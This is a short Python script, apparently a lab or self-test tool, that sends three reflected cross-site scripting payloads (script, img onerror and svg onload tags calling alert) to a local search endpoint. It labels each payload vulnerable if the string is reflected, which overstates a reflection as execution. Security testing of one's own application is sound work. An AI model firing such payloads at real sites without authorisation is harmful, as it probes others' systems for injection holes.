import requests
from datetime import datetime

TARGET_URL = "http://127.0.0.1:5000/search"

PAYLOADS = [
    "<script>alert('XSS1')</script>",
    "<img src=x onerror=alert('XSS2')>",
    "<svg onload=alert('XSS3')>"
]

def run_attack():
    print("Starting XSS attack simulation...\n")

    for payload in PAYLOADS:
        response = requests.get(TARGET_URL, params={"q": payload})

        if payload in response.text:
            print(f"[VULNERABLE] Payload executed: {payload}")
        else:
            print(f"[SAFE] Payload blocked: {payload}")

if __name__ == "__main__":
    run_attack()